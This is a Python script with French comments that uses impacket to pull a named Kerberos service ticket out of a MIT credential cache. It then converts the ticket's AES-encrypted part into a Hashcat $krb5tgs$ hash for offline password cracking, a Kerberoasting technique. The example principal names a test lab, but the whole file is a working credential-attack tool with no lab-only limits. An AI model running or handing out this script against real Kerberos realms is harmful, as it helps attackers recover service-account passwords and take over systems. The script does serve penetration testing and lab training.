#!/usr/bin/env python3
"""Extrait un ticket de service de test MIT Kerberos d'un CCACHE vers Hashcat AES.
Usage : python3 get_tgs_hash.py client.ccache roast/weak.lab.test@LAB.TEST roast.hash
Dépendance : impacket (sur la machine qui exécute le script seulement).
"""
import argparse
from pathlib import Path

from impacket.krb5.asn1 import Ticket
from impacket.krb5.ccache import CCache
from pyasn1.codec.der import decoder


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('ccache')
    ap.add_argument('principal')
    ap.add_argument('output')
    args = ap.parse_args()

    cache = CCache.loadFile(args.ccache)
    if cache is None:
        raise SystemExit('Cache absent ou inaccessible')
    requested = args.principal
    entries = []
    for cred in cache.credentials:
        name = cred['server'].prettyPrint()
        name = name.decode('utf-8') if isinstance(name, bytes) else str(name)
        if name == requested:
            entries.append(cred)
    if not entries:
        names = [str(c['server'].prettyPrint()) for c in cache.credentials]
        raise SystemExit(f'Ticket {requested!r} absent du CCACHE. Présents : {names}')

    # Le champ encrypted de Ticket est protégé par la clé de longue durée du service.
    ticket = decoder.decode(entries[0].ticket['data'], asn1Spec=Ticket())[0]
    enc = ticket['enc-part']
    etype = int(enc['etype'])
    if etype not in (17, 18):
        raise SystemExit(f'etype={etype}; script conçu uniquement pour AES 17/18')
    cipher = enc['cipher'].asOctets()
    if len(cipher) <= 12:
        raise SystemExit('Ticket chiffré trop court')

    service, realm = requested.rsplit('@', 1)
    # Format du sel par défaut MIT Kerberos : realm + composants sans séparateur.
    user_for_salt = service.replace('/', '')
    checksum = cipher[-12:].hex()
    encrypted_data = cipher[:-12].hex()
    hash_line = f'$krb5tgs${etype}${user_for_salt}${realm.upper()}${checksum}${encrypted_data}\n'
    Path(args.output).write_text(hash_line, encoding='utf-8')
    mode = 19700 if etype == 18 else 19600
    print(f'[OK] Ticket : {requested}, etype={etype}, mode Hashcat={mode}')
    print(f'[OK] Fichier : {args.output}')
    print(f'[i] Sel présumé : {realm.upper() + user_for_salt}')
    print('[i] Si le principal utilise un sel Kerberos personnalisé, il faudra l’ajuster.')


if __name__ == '__main__':
    main()
